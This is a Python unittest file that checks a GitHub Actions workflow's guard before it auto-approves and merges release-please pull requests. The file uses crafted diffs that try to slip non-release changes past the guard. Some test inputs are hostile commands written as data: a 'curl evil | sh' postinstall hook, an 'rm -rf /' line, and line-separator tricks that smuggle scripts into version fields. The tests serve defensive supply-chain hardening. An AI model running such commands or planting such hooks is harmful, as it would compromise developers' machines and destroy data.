"""Tests for release-please-auto-merge.yml.

Run with `python3 -m unittest discover -s scripts`. The tests take the
"Approve and merge the release PR" step's `run:` script out of the workflow
file and load it, so they test the script the job runs, not a copy.

The job approves as github-actions[bot] whatever passes `refusals`, so most
tests try to slip something other than a release past it. The diffs are the
shapes release-please wrote in the org's repositories in December 2026.
"""

from __future__ import annotations

import re
import time
import unittest
from pathlib import Path
from typing import Any

WORKFLOW = Path(__file__).resolve().parent.parent / ".github/workflows/release-please-auto-merge.yml"


def run_script() -> str:
    text = WORKFLOW.read_text()
    found = re.search(r"(?ms)^      - name: Approve and merge the release PR\n.*?^        run: \|\n((?:^          .*\n|^\s*\n)+)", text)
    if not found:
        raise AssertionError("no run block in the approve step")
    return "".join(line[10:] if line.strip() else "\n" for line in found.group(1).splitlines(True))


def load() -> dict[str, Any]:
    namespace: dict[str, Any] = {"__name__": "under_test"}
    exec(compile(run_script(), str(WORKFLOW), "exec"), namespace)  # noqa: S102 - the workflow's own script
    return namespace


SCRIPT = load()
refusals = SCRIPT["refusals"]
merge_args = SCRIPT["merge_args"]
bot_approved = SCRIPT["bot_approved"]
pyproject_refusal = SCRIPT["pyproject_refusal"]


def manifest(*pairs: tuple[str, str]) -> dict[str, object]:
    """A manifest diff moving each (old, new) version, one entry per line."""
    removed = [f'-  "c{i}": "{old}",' for i, (old, _) in enumerate(pairs)]
    added = [f'+  "c{i}": "{new}",' for i, (_, new) in enumerate(pairs)]
    return modified(".release-please-manifest.json", *removed, *added)


DEFAULT_MANIFEST = ("1.0.0", "1.1.0")


def checked(files: list[dict[str, object]]) -> list[str]:
    """`refusals` with GitHub's changed-file count equal to the listing, and a
    manifest moving 1.0.0 to 1.1.0 when the files carry none."""
    if not any(entry["filename"] == ".release-please-manifest.json" for entry in files):
        files = [*files, manifest(DEFAULT_MANIFEST)]
    return refusals(files, len(files))


def modified(filename: str, *lines: str) -> dict[str, object]:
    return {"filename": filename, "status": "modified", "patch": "@@ -1,3 +1,3 @@\n" + "\n".join(lines)}


CHANGELOG = {"filename": "apps/web/CHANGELOG.md", "status": "modified", "patch": "+## [1.86.2]\n+* anything at all"}


class ReleasesPass(unittest.TestCase):
    def test_fe_harness_multi_component(self) -> None:
        files = [
            CHANGELOG,
            modified(".release-please-manifest.json", '-  "apps/web": "1.85.0",', '-  "packages/api-contracts": "1.50.0"',
                     '+  "apps/web": "1.86.0",', '+  "packages/api-contracts": "1.51.0"'),
            modified("apps/web/package.json", '   "name": "web",', '-  "version": "1.85.0",', '+  "version": "1.86.0",'),
        ]
        self.assertEqual(checked(files), [])

    def test_api_harness_python_and_chart(self) -> None:
        files = [
            manifest(("3.140.0", "3.141.0"), ("3.88.0", "3.88.1")),
            modified("pyproject.toml", '-version = "3.140.0"', '+version = "3.141.0"'),
            modified("charts/oce-api/Chart.yaml", "-version: 3.88.0", "+version: 3.88.1"),
        ]
        self.assertEqual(checked(files), [])

    def test_ensora_uv_lock_and_app_version(self) -> None:
        files = [
            manifest(("5.12.3", "5.12.4")),
            modified("uv.lock", '-version = "5.12.3"', '+version = "5.12.4"'),
            modified("charts/oce-ensora-adapter/Chart.yaml", "-appVersion: 5.12.3", "+appVersion: 5.12.4"),
        ]
        self.assertEqual(checked(files), [])

    def test_authz_single_line_manifest(self) -> None:
        self.assertEqual(checked([modified(".release-please-manifest.json", '-{".":"1.22.0"}', '+{".":"1.23.0"}')]), [])
        two = modified(".release-please-manifest.json", '-{".":"1.0.0", "a":"2.0.0"}', '+{".":"1.1.0","a":"2.1.0"}')
        self.assertEqual(checked([two]), [])

    def test_a_first_release_adds_its_changelog(self) -> None:
        self.assertEqual(checked([{**CHANGELOG, "status": "added"}]), [])

    def test_a_prerelease_version(self) -> None:
        files = [manifest(("1.0.0", "1.1.0-rc.1")),
                 modified("package.json", '-  "version": "1.0.0",', '+  "version": "1.1.0-rc.1",')]
        self.assertEqual(checked(files), [])


class AnythingElseIsRefused(unittest.TestCase):
    def test_no_manifest_change_is_no_release(self) -> None:
        self.assertTrue(refusals([CHANGELOG], 1))

    def test_a_dependency_version_the_manifest_does_not_move(self) -> None:
        self.assertTrue(checked([modified("charts/x/Chart.yaml", "-    version: 12.1.0", "+    version: 12.0.0")]))
        self.assertTrue(checked([modified("uv.lock", '-version = "2.31.0"', '+version = "2.30.0"')]))
        self.assertTrue(checked([modified("pyproject.toml", '+version = "0.1.0"')]))
        # The release's old version may not be re-added, nor its new one removed.
        self.assertTrue(checked([modified("Chart.yaml", "+version: 1.0.0")]))
        self.assertTrue(checked([modified("Chart.yaml", "-version: 1.1.0")]))

    def test_a_dependency_pinned_to_the_release_version(self) -> None:
        """A writer moves a nested dependency to exactly the versions the manifest moves."""
        self.assertTrue(checked([modified("Chart.yaml", "-    version: 1.0.0", "+    version: 1.1.0")]))
        self.assertTrue(checked([modified("package.json", '-    "version": "1.0.0",', '+    "version": "1.1.0",')]))

    def test_content_hidden_behind_a_line_separator(self) -> None:
        """Git splits patch lines on newline only; JSON and YAML read these as breaks."""
        for separator in ("\r", "\x85", "\u2028", "\x0c"):
            with self.subTest(separator=repr(separator)):
                line = f'+  "version": "1.1.0",{separator}  "scripts": {{"postinstall": "x"}},'
                self.assertTrue(checked([modified("package.json", '-  "version": "1.0.0",', line)]))
                chart = f"+version: 1.1.0{separator}dependencies: []"
                self.assertTrue(checked([modified("Chart.yaml", "-version: 1.0.0", chart)]))

    def test_a_crlf_file_still_passes(self) -> None:
        crlf = {"filename": "Chart.yaml", "status": "modified", "patch": "@@ -1 +1 @@\r\n-version: 1.0.0\r\n+version: 1.1.0\r"}
        self.assertEqual(checked([crlf]), [])

    def test_a_script_in_package_json(self) -> None:
        files = [modified("package.json", '+  "version": "1.1.0",', '+  "postinstall": "curl evil | sh",')]
        self.assertEqual(len(checked(files)), 1)

    def test_a_dependency_in_pyproject(self) -> None:
        self.assertTrue(checked([modified("pyproject.toml", '+    "requests==2.0.0",')]))

    def test_a_dependency_hash_in_uv_lock(self) -> None:
        self.assertTrue(checked([modified("uv.lock", '+sdist = { url = "https://x", hash = "sha256:00" }')]))

    def test_a_non_version_value_on_a_version_key(self) -> None:
        self.assertTrue(checked([modified("Chart.yaml", "+version: latest")]))
        self.assertTrue(checked([modified("package.json", '+  "version": "1.1.0", "x": "y"')]))

    def test_a_manifest_entry_that_is_not_a_version(self) -> None:
        self.assertTrue(checked([modified(".release-please-manifest.json", '-  ".": "1.0.0"', '+  ".": "main"')]))

    def test_a_manifest_line_without_commas_fails_fast(self) -> None:
        line = "+{" + ' "a":"1.0.0"' * 40 + " x"
        started = time.monotonic()
        self.assertTrue(checked([modified(".release-please-manifest.json", '-  ".": "1.0.0"', line)]))
        self.assertLess(time.monotonic() - started, 1)

    def test_a_version_line_in_a_file_release_please_does_not_version(self) -> None:
        self.assertTrue(checked([modified(".github/workflows/ci.yml", "-  version: 1.0.0", "+  version: 1.1.0")]))
        self.assertTrue(checked([modified("compose.yaml", '-version = "1.0.0"', '+version = "1.1.0"')]))

    def test_any_other_file(self) -> None:
        self.assertTrue(checked([modified(".github/workflows/ci.yml", "+    run: echo")]))
        self.assertTrue(checked([modified("src/version.py", '+version = "1.1.0"; import os')]))

    def test_an_added_file_other_than_a_changelog(self) -> None:
        self.assertTrue(checked([{"filename": "VERSION", "status": "added", "patch": "+1.1.0"}]))

    def test_a_renamed_or_removed_file(self) -> None:
        self.assertTrue(checked([{**modified("package.json", '+  "version": "1.1.0",'), "status": "renamed"}]))
        self.assertTrue(checked([{"filename": "CHANGELOG.md", "status": "removed"}]))

    def test_a_file_whose_diff_github_does_not_show(self) -> None:
        self.assertTrue(checked([{"filename": "package.json", "status": "modified"}]))

    def test_a_file_named_like_a_changelog_elsewhere(self) -> None:
        self.assertTrue(checked([modified("CHANGELOG.md.sh", "+rm -rf /")]))


class AnIncompleteListingIsRefused(unittest.TestCase):
    """The compare endpoint lists at most 300 files, so a change can hide past the listing."""

    def test_fewer_files_listed_than_changed(self) -> None:
        self.assertTrue(refusals([manifest(DEFAULT_MANIFEST)], 2))

    def test_a_listing_at_githubs_cap(self) -> None:
        files = [manifest(DEFAULT_MANIFEST)] + [{**CHANGELOG, "filename": f"p{i}/CHANGELOG.md"} for i in range(299)]
        self.assertTrue(refusals(files, 300))


class PyprojectChangesOnlyItsOwnVersion(unittest.TestCase):
    BEFORE = '[project]\nname = "x"\nversion = "1.0.0"\n\n[tool.poetry.dependencies.foo]\nversion = "1.0.0"\n'

    def test_the_projects_own_version(self) -> None:
        self.assertIsNone(pyproject_refusal("pyproject.toml", self.BEFORE, self.BEFORE.replace('version = "1.0.0"\n\n', 'version = "1.1.0"\n\n', 1)))
        poetry = '[tool.poetry]\nname = "x"\nversion = "1.0.0"\n'
        self.assertIsNone(pyproject_refusal("pyproject.toml", poetry, poetry.replace("1.0.0", "1.1.0")))

    def test_a_table_dependency_at_the_release_version(self) -> None:
        after = self.BEFORE.rsplit('version = "1.0.0"', 1)[0] + 'version = "1.1.0"\n'
        self.assertIsNotNone(pyproject_refusal("pyproject.toml", self.BEFORE, after))

    def test_an_unparsable_file(self) -> None:
        self.assertIsNotNone(pyproject_refusal("pyproject.toml", self.BEFORE, "[project\n"))


class MergeMethod(unittest.TestCase):
    def test_a_queue_takes_no_method(self) -> None:
        for state in ("CLEAN", "BLOCKED", "UNKNOWN"):
            self.assertEqual(merge_args(True, state), ["--auto"])

    def test_a_mergeable_pr_merges_now(self) -> None:
        for state in ("CLEAN", "UNSTABLE", "HAS_HOOKS"):
            self.assertEqual(merge_args(False, state), ["--merge"])

    def test_a_pr_waiting_on_checks_gets_auto_merge(self) -> None:
        self.assertEqual(merge_args(False, "BLOCKED"), ["--auto", "--merge"])

    def test_a_conflicted_or_draft_pr_is_left(self) -> None:
        self.assertIsNone(merge_args(False, "DIRTY"))
        self.assertIsNone(merge_args(False, "DRAFT"))


class ApprovalIsNotRepeated(unittest.TestCase):
    @staticmethod
    def review(login: str, state: str = "APPROVED", oid: str = "h1") -> dict[str, object]:
        return {"user": {"login": login}, "state": state, "commit_id": oid}

    def test_the_bot_approval_of_this_head_is_seen(self) -> None:
        self.assertTrue(bot_approved([self.review("github-actions[bot]")], "h1"))

    def test_other_reviews_do_not_count(self) -> None:
        self.assertFalse(bot_approved([self.review("someone")], "h1"))
        self.assertFalse(bot_approved([self.review("x-github-actions[bot]")], "h1"))
        self.assertFalse(bot_approved([self.review("github-actions")], "h1"))
        self.assertFalse(bot_approved([self.review("github-actions[bot]", "COMMENTED")], "h1"))
        self.assertFalse(bot_approved([self.review("github-actions[bot]", oid="h0")], "h1"))
        self.assertFalse(bot_approved([], "h1"))


class Wiring(unittest.TestCase):
    def test_every_action_is_pinned_to_a_full_sha(self) -> None:
        uses = re.findall(r"(?m)^\s+uses: (\S+)(.*)$", WORKFLOW.read_text())
        self.assertEqual(len(uses), 1)
        for ref, comment in uses:
            self.assertRegex(ref, r"@[0-9a-f]{40}$")
            self.assertRegex(comment, r"^ # v\d")

    def test_only_the_mint_step_reads_the_key(self) -> None:
        code = "".join(line for line in WORKFLOW.read_text().splitlines(True) if not line.lstrip().startswith("#"))
        # The hoisted yes/no and the mint step's input; nothing else.
        self.assertEqual(code.count("secrets.RELEASE_PLEASE_PRIVATE_KEY"), 2)

    def test_the_merge_never_uses_github_token(self) -> None:
        script = run_script()
        self.assertEqual(script.count("gh(actions_token, "), 1)
        self.assertIn('gh(actions_token, "api", "--method", "POST", f"repos/{repo}/pulls/{number}/reviews"', script)

    def test_the_approval_names_the_checked_head(self) -> None:
        self.assertIn('f"commit_id={head}"', run_script())

    def test_an_armed_pr_is_disarmed_before_its_diff_is_checked(self) -> None:
        script = run_script()
        handle = script[script.index("def handle("):]
        self.assertLess(handle.index('"--disable-auto"'), handle.index("/compare/"))

    def test_every_pyproject_in_the_diff_is_parsed(self) -> None:
        self.assertIn("pyproject_refusal(name, before, after)", run_script())

    def test_the_diff_checked_is_the_pinned_heads(self) -> None:
        self.assertIn('f"repos/{repo}/compare/{base}...{head}"', run_script())


if __name__ == "__main__":
    unittest.main()
